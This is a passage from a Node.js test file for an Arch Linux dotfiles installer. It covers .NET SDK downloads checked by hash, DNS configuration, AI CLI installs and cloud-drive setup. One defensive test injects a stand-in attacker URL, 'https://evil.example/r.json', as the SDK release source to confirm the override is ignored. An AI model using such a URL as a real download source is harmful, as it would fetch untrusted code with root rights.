        assert.match(run("echo 'echo installed'").stdout, /rc=1/, "the installer ran but left no ~/.local/bin/claude");
        const ok = run(`echo 'mkdir -p "$HOME/.local/bin"; printf "#!/bin/sh\\necho 2.0.0\\n" > "$HOME/.local/bin/claude"; chmod +x "$HOME/.local/bin/claude"'`);
        assert.match(ok.stdout, /rc=0/, ok.stderr);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

// audit 7 R4#F9: the steps left by hand after an install (sign in to Codex / Claude Code / GitHub CLI,
// playwright's browser, enrol a finger) were only lines in the install log — now steps the shell shows
// (Settings → About), each one an id the shell knows (hoangducdt-sell lib/nextsteps.js)
test("next_step: the manual steps of codex, claude, dev and fingerprint are left for the shell, with ids it knows (audit 7 R4#F9)", () => {
    const want = { "82-codex.sh": ["codex-login"], "81-claude.sh": ["claude-login"], "60-dev.sh": ["gh-login", "gh-codeql", "playwright-browser"], "94-fingerprint.sh": ["fingerprint-enroll"], "76-onedrive.sh": ["sell-onedrive-login"], "78-gdrive.sh": ["sell-gdrive-login"] };   // (76: audit 11 R4#4)
    for (const [f, ids] of Object.entries(want)) {
        const src = fs.readFileSync(path.join(root, "modules", f), "utf8");
        for (const id of ids) assert.match(src, new RegExp("next_step " + id + "\\b"), f + ": " + id);
    }
    const sell = path.join(root, "..", "hoangducdt-sell", "lib", "nextsteps.js");
    if (!fs.existsSync(sell)) return;     // (CI: the shell's checkout is not beside this one)
    const known = Object.keys(require(sell).STEPS);
    for (const f of fs.readdirSync(path.join(root, "modules")))
        for (const m of fs.readFileSync(path.join(root, "modules", f), "utf8").matchAll(/next_step ([a-z0-9-]+)/g))
            assert.ok(known.includes(m[1]), f + ": next_step " + m[1] + " is not a step the shell knows");
});

// the module put in only the CLI: the ChatGPT desktop app had to be installed by hand afterwards
test("codex: the ChatGPT desktop app comes with the CLI, also when a codex of the user's own is kept", () => {
    const fresh = runMod("codex", { GPU: "nvidia" }, { codex: "exit 1" });
    assert.match(fresh, /pkg_install openai-codex$/m);
    assert.match(fresh, /pkg_install chatgpt-desktop$/m);
    const own = runMod("codex", { GPU: "nvidia" }, { codex: "echo codex-cli 9.9" });
    assert.doesNotMatch(own, /pkg_install openai-codex/);
    assert.match(own, /pkg_install chatgpt-desktop$/m);
});

// .NET (audit 11 R1#2, R2#2, R3#1, R3#2): every major's SDK and runtimes from pacman (11 Arch, 10 Arch's
// dotnet-sdk-10.0, 9 AUR); Arch's SDKs are 1xx only, so Microsoft's SDK 10.0.4xx (global.json pins, C# Dev
// Kit) goes beside them — its sdk/<v> and sdk-manifests/<band> only, never shared/, packs/, templates/
// (pacman then refused dotnet-runtime-10.0: "exists in filesystem"). Root downloads and checks it itself.
function devSdk(opts = {}) {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-sdk-"));
    const bin = path.join(d, "bin"), home = path.join(d, "home"), pay = path.join(d, "pay"), sys = path.join(d, "sys"), stage = path.join(d, "stage");
    for (const x of [bin, home, pay, stage]) fs.mkdirSync(x);
    const put = (root, rel, body) => { fs.mkdirSync(path.dirname(path.join(root, rel)), { recursive: true }); fs.writeFileSync(path.join(root, rel), body); };
    if (!opts.noSystem) {
        // Arch's: dotnet-sdk (11) + dotnet-sdk-10.0 (1xx) with their runtimes, packs, templates
        put(sys, "dotnet", "arch-host"); fs.chmodSync(path.join(sys, "dotnet"), 0o755);
        for (const rel of ["host/fxr/11.0.1/libhostfxr.so", "sdk/11.0.101/dotnet.dll", "sdk/10.0.116/dotnet.dll", "shared/Microsoft.NETCore.App/10.0.16/x",
            "packs/Microsoft.NETCore.App.Ref/10.0.16/x", "templates/10.0.16/x", "sdk-manifests/10.0.100/x"]) put(sys, rel, "arch");
    }
    for (const [rel, body] of Object.entries(opts.old || {})) put(sys, rel, body);
    if (opts.mark) fs.writeFileSync(path.join(sys, ".hoangducdt-dot-sdk10"), opts.mark.join("\n") + "\n");
    // the archive: Microsoft's layout (runtime, packs, templates too — never to be copied)
    const v = opts.v || "10.0.405";
    for (const [rel, body] of [["dotnet", "ms-host"], ["host/fxr/10.0.16/libhostfxr.so", "ms"], [`sdk/${v}/dotnet.dll`, v], [`sdk/${v}/x/y.dll`, "y"],
        ["shared/Microsoft.NETCore.App/10.0.16/x", "ms-rt"], ["packs/Microsoft.NETCore.App.Ref/10.0.16/x", "ms-ref"],
        ["sdk-manifests/10.0.100/x", "ms-m1"], ["sdk-manifests/10.0.400/x", "m"], ["templates/10.0.16/x", "ms-t"]]) put(pay, rel, body);
    const tgz = path.join(d, "sdk.tar.gz");
    spawnSync("tar", ["-czf", tgz, "-C", pay, "."]);
    const sha = require("crypto").createHash("sha512").update(fs.readFileSync(tgz)).digest("hex");
    const files = (ver, hash) => [{ name: "dotnet-sdk-linux-x64.tar.gz", rid: "linux-x64", url: `https://builds.dotnet.microsoft.com/dotnet/Sdk/${ver}/x.tar.gz`, hash },
        { name: "dotnet-sdk-linux-arm64.tar.gz", rid: "linux-arm64", url: `https://builds.dotnet.microsoft.com/dotnet/Sdk/${ver}/a.tar.gz`, hash: sha }];
    const releases = opts.releases || [
        // a newer patch whose runtime Arch has not yet: never picked
        { runtime: { version: "10.0.17" }, sdk: { version: "10.0.406", files: files("10.0.406", sha) } },
        { runtime: { version: "10.0.16" }, sdks: [{ version: v, files: files(v, opts.badHash ? "0".repeat(128) : sha) }, { version: "10.0.116", files: files("10.0.116", sha) }] }];
    const rel = path.join(d, "releases.json");
    fs.writeFileSync(rel, JSON.stringify({ "latest-sdk": "10.0.406", releases }));
    fs.writeFileSync(path.join(bin, "sudo"), '#!/bin/sh\necho "sudo $*" >&2\ncase "$*" in *" /etc/"*) exit 0;; esac\nexec "$@"\n', { mode: 0o755 });
    fs.writeFileSync(path.join(bin, "pacman"), `#!/bin/sh
case "$1" in
  -Q) [ -n "$T_RT" ] && echo "dotnet-runtime-10.0 $T_RT" || exit 1 ;;
  -Qqo) for o in $T_OWNED; do [ "$3" = "$T_SYS/$o" ] && { echo pkg; exit 0; }; done; exit 1 ;;
esac`, { mode: 0o755 });
    fs.writeFileSync(path.join(bin, "curl"), opts.offline ? '#!/bin/sh\necho "curl $*" >&2\nexit 7\n'
        : '#!/bin/sh\necho "curl $*" >&2\nout=""; while [ $# -gt 1 ]; do [ "$1" = -o ] && out="$2"; shift; done\ncase "$1" in *releases.json) cp "$REL" "$out";; *) echo "curl-archive" >&2; cp "$TGZ" "$out";; esac\n', { mode: 0o755 });
    const planf = path.join(d, "plan");
    const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/60-dev.sh"; ${opts.call || "dotnet_sdk10"}`], { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: home, XDG_CACHE_HOME: "",
        DOT_DRY: opts.dry ? "1" : "0", DOT_PLAN: opts.dry ? planf : "", T_ROOT: root, REL: rel, TGZ: tgz, BACKUP: path.join(home, ".dotfiles-backup/20260101-000000"),
        DOTNET_SYSTEM: sys, DOTNET_STAGE: stage, T_SYS: sys, T_RT: opts.rt === undefined ? "10.0.16.sdk116-1" : opts.rt, T_OWNED: (opts.owned || []).join(" ") } });
    const all = {};
    if (fs.existsSync(sys)) for (const f of fs.readdirSync(sys, { recursive: true })) if (fs.statSync(path.join(sys, f)).isFile()) all[f] = fs.readFileSync(path.join(sys, f), "utf8");
    const read = f => f in all ? all[f] : null;
    const man = path.join(home, ".dotfiles-backup/20260101-000000/manifest.tsv");
    const out = { log: r.stdout + r.stderr, read, files: Object.keys(all), mark: read(".hoangducdt-dot-sdk10"), stage: fs.readdirSync(stage),
        home: fs.readdirSync(home).filter(x => x !== ".dotfiles-backup"), plan: fs.existsSync(planf) ? fs.readFileSync(planf, "utf8") : "",
        manifest: fs.existsSync(man) ? fs.readFileSync(man, "utf8") : "" };
    fs.rmSync(d, { recursive: true, force: true });
    return out;
}
test("dev: .NET — Microsoft's SDK 10.0.4xx beside Arch's: sdk/ and sdk-manifests/ only, its runtime not newer than Arch's; root downloads and checks it", () => {
    let r = devSdk();
    assert.equal(r.read("sdk/10.0.405/dotnet.dll"), "10.0.405");
    assert.equal(r.read("sdk/10.0.405/x/y.dll"), "y");
    assert.equal(r.read("sdk-manifests/10.0.400/x"), "m");
    assert.equal(r.read("sdk/10.0.406/dotnet.dll"), null, "a runtime newer than Arch's dotnet-runtime-10.0: not picked");
    for (const f of ["shared/Microsoft.NETCore.App/10.0.16/x", "packs/Microsoft.NETCore.App.Ref/10.0.16/x", "templates/10.0.16/x", "sdk-manifests/10.0.100/x", "dotnet"])
        assert.equal(r.read(f), f === "dotnet" ? "arch-host" : "arch", f + ": Arch's, never Microsoft's");
    assert.ok(!r.files.some(f => f.startsWith("host/fxr/10.")), "host/ never written");
    assert.deepEqual(r.mark.trim().split("\n").sort(), ["sdk-manifests/10.0.400", "sdk/10.0.405"]);
    assert.match(r.manifest, /^dotnetdir\t.*\/sdk\/10\.0\.405$/m, "--restore / --uninstall take it away");
    assert.deepEqual(r.home, [], "nothing in the user's home: no download of the user's, no ~/.dotnet");
    assert.deepEqual(r.stage, [], "root's scratch folder removed");
    assert.match(r.log, /dotnet-sdk install \S+ \S+ https:\/\/\S+releases\.json linux-x64 \.hoangducdt-dot-sdk10 10\.0\.16\n/, "root is given no hash and no archive");
    assert.match(r.log, /curl .*--proto =https .*--speed-time \d+ --speed-limit \d+/);
    // the archive not matching the list's sha512: nothing goes in
    r = devSdk({ badHash: true });
    assert.equal(r.read("sdk/10.0.405/dotnet.dll"), null);
    assert.equal(r.mark, null);
    assert.match(r.log, /!! .*10\.0\.4xx/);
    // dry run (--plan): what it would put in is listed; nothing downloaded
    r = devSdk({ dry: true });
    assert.match(r.plan, /^file\t.*\/sdk\/10\.0\.4xx$/m);
    assert.doesNotMatch(r.log, /curl /);
    // no Arch dotnet-runtime-10.0 (dotnet-sdk-10.0 unticked) or no system .NET: nothing
    assert.doesNotMatch(devSdk({ rt: "" }).log, /curl /);
    assert.doesNotMatch(devSdk({ noSystem: true }).log, /curl /);
    // Microsoft's newest whose runtime Arch has is a 1xx: not downloaded
    r = devSdk({ releases: [{ runtime: { version: "10.0.16" }, sdk: { version: "10.0.116", files: [] } }] });
    assert.doesNotMatch(r.log, /curl-archive/);
    assert.match(r.log, /chưa có \.NET SDK 10\.0\.400/);
});
test("dev: .NET — whole already: nothing downloaded; a newer patch takes the listed one's place; a package's folder is never removed", () => {
    let r = devSdk({ old: { "sdk/10.0.405/dotnet.dll": "10.0.405" }, mark: ["sdk/10.0.405"] });
    assert.doesNotMatch(r.log, /curl-archive/);
    assert.match(r.log, /10\.0\.405 đã có/);
    r = devSdk({ old: { "sdk/10.0.404/dotnet.dll": "old", "sdk-manifests/10.0.300/x": "old" }, mark: ["sdk/10.0.404", "sdk-manifests/10.0.300"], owned: ["sdk-manifests/10.0.300"] });
    assert.equal(r.read("sdk/10.0.405/dotnet.dll"), "10.0.405");
    assert.equal(r.read("sdk/10.0.404/dotnet.dll"), null, "the old patch taken away");
    assert.equal(r.read("sdk-manifests/10.0.300/x"), "old", "a folder a package owns now: kept");
    // a folder not in the list is never taken away (not ours)
    r = devSdk({ old: { "sdk/10.0.404/dotnet.dll": "mine" } });
    assert.equal(r.read("sdk/10.0.404/dotnet.dll"), "mine");
    // offline: a warning, nothing changed
    r = devSdk({ offline: true });
    assert.match(r.log, /!! .*cần mạng/);
});
// audit 11 R1#2: a copy cut off (Ctrl-C, power, sudo's ticket) left sdk/<v>.hd-new; the next run copied into
// it — an SDK nested in a folder without dotnet.dll, listed, "installed" for ever
test("dev: .NET — an SDK left half-copied by a cut-off run is replaced whole, never nested", () => {
    let r = devSdk({ old: { "sdk/10.0.405.hd-new/f1.dll": "cut", "sdk-manifests/10.0.400.hd-new/x": "cut" } });
    assert.equal(r.read("sdk/10.0.405/dotnet.dll"), "10.0.405");
    assert.ok(!r.files.some(f => /\.hd-new|sdk\/10\.0\.405\/10\.0\.405|f1\.dll/.test(f)), r.files.join(" "));
    // one listed but not whole (no dotnet.dll): put in again
    r = devSdk({ old: { "sdk/10.0.405/f1.dll": "half" }, mark: ["sdk/10.0.405"] });
    assert.equal(r.read("sdk/10.0.405/dotnet.dll"), "10.0.405");
    assert.equal(r.read("sdk/10.0.405/f1.dll"), null);
});
// audit 11 R2#2: the folders root writes / removes and the list's URL came from the session's environment
test("dev: .NET — DOTNET_SYSTEM / DOTNET_STAGE / DOTNET_RELEASES change nothing outside the test runner", () => {
    const env = { ...process.env, T_ROOT: root, DOTNET_SYSTEM: "/home/x", DOTNET_STAGE: "/home/x", DOTNET_RELEASES: "https://evil.example/r.json" };
    delete env.NODE_TEST_CONTEXT;
    const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/60-dev.sh"; echo "$DOTNET_SYSTEM|$DOTNET_STAGE|$DOTNET_RELEASES"`], { encoding: "utf8", env });
    assert.equal(r.stdout.trim().split("\n").pop(), "/usr/share/dotnet|/var/tmp|https://builds.dotnet.microsoft.com/dotnet/release-metadata/10.0/releases.json");
});
// audit 11 R3#1: what an older version copied (shared/, packs/, templates/) goes before pacman puts Arch's in
test("dev: .NET — runtimes / packs an older version copied are taken away before pacman; Arch's and the SDK kept", () => {
    const r = devSdk({ call: "dotnet_legacy_off", old: { "shared/Microsoft.AspNetCore.App/10.0.16/x": "ms", "templates/10.0.15/x": "ms", "sdk/10.0.405/dotnet.dll": "10.0.405", "../outside/x": "keep" },
        mark: ["shared/Microsoft.AspNetCore.App/10.0.16", "templates/10.0.15", "sdk/10.0.405", "shared/Microsoft.NETCore.App/10.0.16", "../outside"],
        owned: ["shared/Microsoft.NETCore.App/10.0.16"] });
    assert.equal(r.read("shared/Microsoft.AspNetCore.App/10.0.16/x"), null);
    assert.equal(r.read("templates/10.0.15/x"), null);
    assert.equal(r.read("shared/Microsoft.NETCore.App/10.0.16/x"), "arch", "a package's: kept");
    assert.equal(r.read("sdk/10.0.405/dotnet.dll"), "10.0.405");
    assert.equal(r.mark.trim(), "sdk/10.0.405");
    assert.doesNotMatch(devSdk({ call: "dotnet_legacy_off", mark: ["sdk/10.0.405"] }).log, /sudo bash/, "nothing old: root not asked");
});

// the env files an older version wrote (~/.dotnet first in PATH, DOTNET_ROOT) hide the system's SDKs: taken away
function devDotnetOff(opts) {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-net-"));
    const bin = path.join(d, "bin"), home = path.join(d, "home");
    for (const x of [bin, home]) fs.mkdirSync(x);
    fs.mkdirSync(path.join(home, ".config/fish/conf.d"), { recursive: true }); fs.mkdirSync(path.join(home, ".config/environment.d"), { recursive: true });
    const mark = opts.ours ? "# hoangducdt-dot (module 60-dev): x\n" : "# mine\n";
    fs.writeFileSync(path.join(home, ".config/fish/conf.d/dotnet.fish"), mark);
    fs.writeFileSync(path.join(home, ".config/environment.d/60-dotnet.conf"), mark);
    fs.writeFileSync(path.join(bin, "sudo"), '#!/bin/sh\necho "sudo $*" >&2\ncase "$1" in test) exit 1;; esac\n', { mode: 0o755 });
    fs.writeFileSync(path.join(bin, "curl"), '#!/bin/sh\necho "curl $*" >&2\nexit 7\n', { mode: 0o755 });
    const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/60-dev.sh"; dotnet_env_off`], { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: home, DOT_DRY: opts.dry ? "1" : "0", T_ROOT: root, BACKUP: path.join(home, ".dotfiles-backup/20260101-000000") } });
    const read = f => fs.existsSync(f) ? fs.readFileSync(f, "utf8") : null;
    const out = { log: r.stdout + r.stderr, conf: read(path.join(home, ".config/fish/conf.d/dotnet.fish")), env: read(path.join(home, ".config/environment.d/60-dotnet.conf")) };
    fs.rmSync(d, { recursive: true });
    return out;
}
test("dev: the ~/.dotnet env files an older version wrote are taken away; the user's own kept", () => {
    let r = devDotnetOff({ ours: true });
    assert.doesNotMatch(r.log, /curl /);
    assert.equal(r.conf, null, "fish env taken away");
    assert.equal(r.env, null, "environment.d taken away");
    assert.match(r.log, /sudo rm -f -- \/etc\/profile\.d\/hoangducdt-dotnet\.sh/);
    r = devDotnetOff({ ours: true, dry: true });
    assert.match(r.log, /\[dry-run\] rm \S+\/conf\.d\/dotnet\.fish/);
    assert.notEqual(r.conf, null, "dry run: nothing removed");
    r = devDotnetOff({ ours: false });
    assert.equal(r.conf, "# mine\n");
    assert.equal(r.env, "# mine\n");
});

test("antigravity: puts in the app and its CLI, in the AI group, off by default", () => {
    const out = runMod("antigravity", {}, {});
    assert.match(out, /pkg_install antigravity$/m);
    assert.match(out, /pkg_install antigravity-cli$/m);
    assert.match(out, /next_step antigravity-login$/m, "its sign-in shown in the shell (audit 8 R4#M2)");
    const head = fs.readFileSync(path.join(root, "modules/83-antigravity.sh"), "utf8");
    assert.match(head, /^# group: AI$/m);
    assert.match(head, /^# default: off$/m);
});

// audit 7 R5#F8: fastfetch's animated logo (every new terminal: the fish greeting runs it) looped
// forever — kitty redrew it ~24 times a second while nothing moved. fastfetch runs `kitten icat` with
// no --loop (kitty's default: forever), so the function puts a kitten in front that plays it 3 times
test("fastfetch: the animated logo plays a few times, then stays still (audit 7 R5#F8)", () => {
    const shim = path.join(root, "home/.local/share/hoangducdt-dot/fetch/kitten");
    assert.ok(fs.statSync(shim).mode & 0o111, "executable");
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-kit-"));
    try {
        const real = path.join(d, "kitten");
        fs.writeFileSync(real, '#!/bin/sh\nprintf "%s\\n" "$@"\n', { mode: 0o755 });
        const run = (...a) => spawnSync(shim, a, { encoding: "utf8", env: { ...process.env, HD_KITTEN: real } }).stdout.trim().split("\n");
        assert.deepEqual(run("icat", "-n", "--stdin=no", "/x.gif"), ["icat", "--loop=3", "-n", "--stdin=no", "/x.gif"]);
        assert.deepEqual(run("@", "ls"), ["@", "ls"], "other kittens as they are");
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
    const fn = fs.readFileSync(path.join(root, "home/.config/fish/functions/fastfetch.fish"), "utf8");
    assert.match(fn, /env HD_KITTEN=\(command -s kitten\) PATH=\$HOME\/\.local\/share\/hoangducdt-dot\/fetch:\(string join : \$PATH\) fastfetch --logo-type kitty-icat/);
});

// audit 8 R2#H1: a program in the home (the user can write it — an AUR build too) ran on the installer's
// TTY, which holds the sudo ticket (4.15): "sudo -n" from it got root. Run detached from it, as untrusted().
test("claude / codex: their programs in the home never run on the installer's TTY", { skip: !fs.existsSync("/usr/bin/script") && "no script(1)" }, () => {
    for (const [mod, name] of [["81-claude", "claude"], ["82-codex", "codex"]]) {
        const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-tty-"));
        const home = path.join(d, "home"), lb = path.join(home, ".local/bin"), proof = path.join(d, "tty");
        fs.mkdirSync(lb, { recursive: true });
        fs.writeFileSync(path.join(lb, name), `#!/bin/sh\ntty >> "${proof}" 2>&1\necho ${name} 9.9\n`, { mode: 0o755 });
        const fakeBin = path.join(d, "bin"); fs.mkdirSync(fakeBin);
        fs.writeFileSync(path.join(fakeBin, "pacman"), "#!/bin/sh\nexit 1\n", { mode: 0o755 });
        const cmd = `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/${mod}.sh"; main`;
        spawnSync("script", ["-qec", `bash -c '${cmd}'`, "/dev/null"], { encoding: "utf8",
            env: { ...process.env, PATH: fakeBin + ":" + process.env.PATH, HOME: home, USER: "u", DOT_DRY: "1", DOT: root, T_ROOT: root, DOT_LOGS: path.join(d, "logs") } });
        const seen = fs.existsSync(proof) ? fs.readFileSync(proof, "utf8") : "";
        fs.rmSync(d, { recursive: true });
        assert.notEqual(seen, "", `${name} ran`);
        assert.doesNotMatch(seen, /\/dev\//, `${name} saw the TTY: ${seen}`);
    }
});

// sell 6.143.3: RGB / ARGB lighting — OpenRGB (its udev rules let the user reach the devices) and i2c-dev
// at every boot (RAM / motherboards on SMBus); the shell's own switch is left to the user
test("rgb: off by default; openrgb, i2c-dev loaded now and at boot, udev rules applied; shell setting untouched", () => {
    const src = fs.readFileSync(path.join(root, "modules/56-rgb.sh"), "utf8");
    assert.match(src, /^# default: off$/m);
    assert.match(src, /^# title\[en\]: /m);
    assert.match(src, /^# title\[zh\]: /m);
    const out = runMod("rgb", {}, {});
    assert.match(out, /openrgb/);
    assert.match(out, /ghi \/etc\/modules-load\.d\/hoangducdt-i2c-dev\.conf|write \/etc\/modules-load\.d\/hoangducdt-i2c-dev\.conf/);
    assert.match(out, /sudo modprobe i2c-dev/);
    assert.match(out, /sudo udevadm control --reload-rules/);
    assert.match(out, /sudo udevadm trigger/);
    assert.doesNotMatch(out, /rgb\.enabled/);
    assert.doesNotMatch(out, /REAL CALL/);
});

// The DNS picked here went only into the wired profile: Wi-Fi (every network, new ones too) kept the
// router's DNS. A provider / custom DNS is also NetworkManager's global DNS (conf.d), which overrides
// every connection's; DoT names as dns+tls:// URIs, the DoT mode as every connection's default.
// "auto" takes it away (back to each network's own).
test("network: the DNS picked is NetworkManager's global DNS (every connection, Wi-Fi too); auto removes it", () => {
    const ip = "printf '2: enp5s0: <BROADCAST>\\n'";
    let out = runMod("network", { IFACE: "enp5s0", DNS_PROVIDER: "cloudflare", DNS_OVER_TLS: "opportunistic" }, { ip });
    assert.match(out, /ghi \/etc\/NetworkManager\/conf\.d\/zz-hoangducdt-dns\.conf/);
    assert.match(out, /\[global-dns-domain-\*\]/);
    assert.match(out, /servers=dns\+tls:\/\/1\.1\.1\.1#cloudflare-dns\.com,dns\+tls:\/\/1\.0\.0\.1#cloudflare-dns\.com,dns\+tls:\/\/\[2606:4700:4700::1111\]#cloudflare-dns\.com/);
    assert.match(out, /connection\.dns-over-tls=1/);
    assert.match(out, /sudo nmcli general reload conf/);
    out = runMod("network", { IFACE: "enp5s0", DNS_PROVIDER: "custom", DNS_IPV4: "9.9.9.9", DNS_IPV6: "", DNS_OVER_TLS: "no" }, { ip });
    assert.match(out, /servers=9\.9\.9\.9\n/);
    assert.match(out, /connection\.dns-over-tls=0/);
    out = runMod("network", { IFACE: "enp5s0", DNS_PROVIDER: "auto", DNS_OVER_TLS: "no" }, { ip });
    assert.doesNotMatch(out, /ghi \/etc\/NetworkManager\/conf\.d/);
    assert.match(out, /sudo rm -f -- \/etc\/NetworkManager\/conf\.d\/zz-hoangducdt-dns\.conf/);
    // a static address without a DNS: the gateway stays the wired profile's, not every network's
    out = runMod("network", { IFACE: "enp5s0", DNS_PROVIDER: "auto", STATIC_IPV4: "10.0.0.5/24", GATEWAY_IPV4: "10.0.0.1", DNS_OVER_TLS: "no" }, { ip });
    assert.doesNotMatch(out, /global-dns/);
});

// audit 11 R4#1: NetworkManager's global DNS never reached systemd-resolved (its systemd-resolved plugin
// takes no global-dns: "dns+tls://" is for dnsconfd only) — resolved used its built-in fallback, no DoT,
// while Settings showed the choice. The DNS and the DoT mode go where resolved reads them.
test("network: DNS lands where systemd-resolved reads it (resolved.conf.d: DNS=, DNSOverTLS=, Domains=~., no fallback); auto removes it", () => {
    const ip = "printf '2: enp5s0: <BROADCAST>\\n'";
    let out = runMod("network", { IFACE: "enp5s0", DNS_PROVIDER: "cloudflare", DNS_FALLBACK: "quad9", DNS_OVER_TLS: "opportunistic" }, { ip });
    assert.match(out, /ghi \/etc\/systemd\/resolved\.conf\.d\/zz-hoangducdt-dns\.conf/);
    assert.match(out, /^\[dry-run\] {3}DNS=1\.1\.1\.1#cloudflare-dns\.com 1\.0\.0\.1#cloudflare-dns\.com 9\.9\.9\.9#dns\.quad9\.net 149\.112\.112\.112#dns\.quad9\.net 2606:4700:4700::1111#cloudflare-dns\.com/m);
    assert.match(out, /^\[dry-run\] {3}DNSOverTLS=opportunistic$/m);
    assert.match(out, /^\[dry-run\] {3}Domains=~\.$/m);
    assert.match(out, /^\[dry-run\] {3}FallbackDNS=$/m);
    assert.match(out, /sudo systemctl try-reload-or-restart systemd-resolved\.service/);
    out = runMod("network", { IFACE: "enp5s0", DNS_PROVIDER: "custom", DNS_IPV4: "9.9.9.9", DNS_IPV6: "", DNS_OVER_TLS: "no" }, { ip });
    assert.match(out, /^\[dry-run\] {3}DNSOverTLS=no$/m);
    out = runMod("network", { IFACE: "enp5s0", DNS_PROVIDER: "auto", DNS_OVER_TLS: "no" }, { ip });
    assert.match(out, /sudo rm -f -- \/etc\/systemd\/resolved\.conf\.d\/zz-hoangducdt-dns\.conf/);
});

// sell 6.159.12: OneDrive is the shell's own — the packages its installer lists for the group, built for
// this user, turned on; what the older module left (the onedrive client's unit, the rclone mount,
// OneDriveGUI at login) turned off, the rest of the login lines kept
test("onedrive: the shell's group installed and built, its service on; the older OneDrive turned off", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-od-"));
    try {
        const sell = path.join(d, "sell"), log = path.join(d, "log"), bin = path.join(d, "bin");
        fs.mkdirSync(path.join(sell, "scripts"), { recursive: true }); fs.mkdirSync(bin);
        fs.writeFileSync(path.join(sell, "scripts/install.sh"), `[ "$*" = "--list onedrive" ] && printf 'go\\nfuse3\\nnautilus-python\\n'\n`);
        fs.writeFileSync(path.join(sell, "scripts/onedrive-build.sh"), `echo build >> "${log}"\n`);
        fs.writeFileSync(path.join(bin, "systemctl"), `#!/bin/sh\necho "systemctl $*" >> "${log}"\ncase "$*" in *is-enabled*rclone-onedrive*) exit 0;; *is-enabled*|*is-active*) exit 1;; esac\n`, { mode: 0o755 });
        const as = path.join(d, ".config/niri/cfg/autostart.local.kdl");
        fs.mkdirSync(path.dirname(as), { recursive: true });
        fs.writeFileSync(as, 'spawn-sh-at-startup "exec discord" // discord\nspawn-sh-at-startup "exec onedrivegui" // onedrivegui\n');
        const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/76-onedrive.sh"; untrusted() { "$@"; }; pkg_install() { echo "pkg $*" >> "${log}"; }; main`],
            { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: d, SELL_DIR: sell, DOT_DRY: "0" } });
        assert.equal(r.status, 0, r.stdout + r.stderr);
        const calls = fs.readFileSync(log, "utf8").trim().split("\n");
        assert.ok(calls.includes("pkg go fuse3 nautilus-python"), calls.join("\n"));
        assert.ok(calls.indexOf("build") > calls.indexOf("pkg go fuse3 nautilus-python"));
        assert.ok(calls.includes("systemctl --user enable sell-onedrive.service"));
        assert.ok(calls.includes("systemctl --user disable --now rclone-onedrive.service"));
        assert.ok(!calls.includes("systemctl --user disable --now onedrive.service"), "not on: left alone");
        assert.equal(fs.readFileSync(as, "utf8"), 'spawn-sh-at-startup "exec discord" // discord\n');
        const dry = runMod("onedrive", {});
        assert.match(dry, /onedrive-build\.sh/);
        assert.doesNotMatch(dry, /REAL CALL/);
    } finally { fs.rmSync(d, { recursive: true, force: true }); }
});

// sell 6.160.6: two options, each with its folder — handed to the shell's program before the first start, so
// there is nothing to set again in Settings; none picked: the program's default (nothing written)
test("cloud drives: the folder picked goes to each one's settings; empty = the default; a refused one is said and not turned on", () => {
    const d = fs.mkdtempSync(path.join(os.tmpdir(), "hd-cloud-"));
    try {
        const sell = path.join(d, "sell"), log = path.join(d, "log"), bin = path.join(d, "bin"), warn = path.join(d, "warn");
        for (const x of [path.join(sell, "scripts"), bin, path.join(d, ".local/bin")]) fs.mkdirSync(x, { recursive: true });
        fs.writeFileSync(path.join(sell, "scripts/install.sh"), `case "$*" in "--list onedrive"|"--list gdrive") printf 'go\nfuse3\n';; esac
`);
        fs.writeFileSync(path.join(sell, "scripts/onedrive-build.sh"), `echo build >> "${log}"
`);
        fs.writeFileSync(path.join(d, ".local/bin/sell-onedrive"), `#!/bin/sh
echo "sell $*" >> "${log}"
case "$4" in *full) echo "not empty" >&2; exit 1;; esac
`, { mode: 0o755 });
        fs.writeFileSync(path.join(bin, "systemctl"), `#!/bin/sh
echo "systemctl $*" >> "${log}"
case "$*" in *is-enabled*|*is-active*) exit 1;; esac
`, { mode: 0o755 });
        const go = (mod, env) => {
            fs.rmSync(log, { force: true }); fs.rmSync(warn, { force: true });
            const r = spawnSync("bash", ["-c", `. "$T_ROOT/lib/common.sh"; . "$T_ROOT/modules/${mod}.sh"; untrusted() { "$@"; }; pkg_install() { :; }; main`],
                { encoding: "utf8", env: { ...process.env, PATH: bin + ":" + process.env.PATH, HOME: d, SELL_DIR: sell, DOT_DRY: "0", DOT_LANG: "vi", DOT_WARNFILE: warn, ...env } });
            assert.equal(r.status, 0, r.stdout + r.stderr);
            return fs.readFileSync(log, "utf8");
        };
        for (const [mod, a, key] of [["76-onedrive", "onedrive", "ONEDRIVE_DIR"], ["78-gdrive", "gdrive", "GDRIVE_DIR"]]) {
            let c = go(mod, { [key]: d + "/My Cloud/" + a + "/" });
            assert.match(c, new RegExp(`^sell --account ${a} folder ${d}/My Cloud/${a}$`, "m"));
            assert.ok(c.indexOf("folder") < c.indexOf(`enable sell-${a}.service`), c);
            c = go(mod, {});
            assert.doesNotMatch(c, /folder/);
            assert.match(c, new RegExp(`enable sell-${a}\\.service`));
            assert.ok(fs.existsSync(path.join(d, "My Cloud", a)), "made while installing");
            fs.writeFileSync(path.join(d, "file"), "");                   // (nothing can be made under a file)
            c = go(mod, { [key]: path.join(d, "file/x") });
            // (checked first since sell audit 6.160.8 N9, then made: not turned on)
            assert.doesNotMatch(c, new RegExp(`enable sell-${a}`));
            assert.match(fs.readFileSync(warn, "utf8"), /không tạo được thư mục/);
            c = go(mod, { [key]: d + "/full" });
            assert.doesNotMatch(c, new RegExp(`enable sell-${a}`));
            assert.match(fs.readFileSync(warn, "utf8"), /không dùng được thư mục .*\/full/);
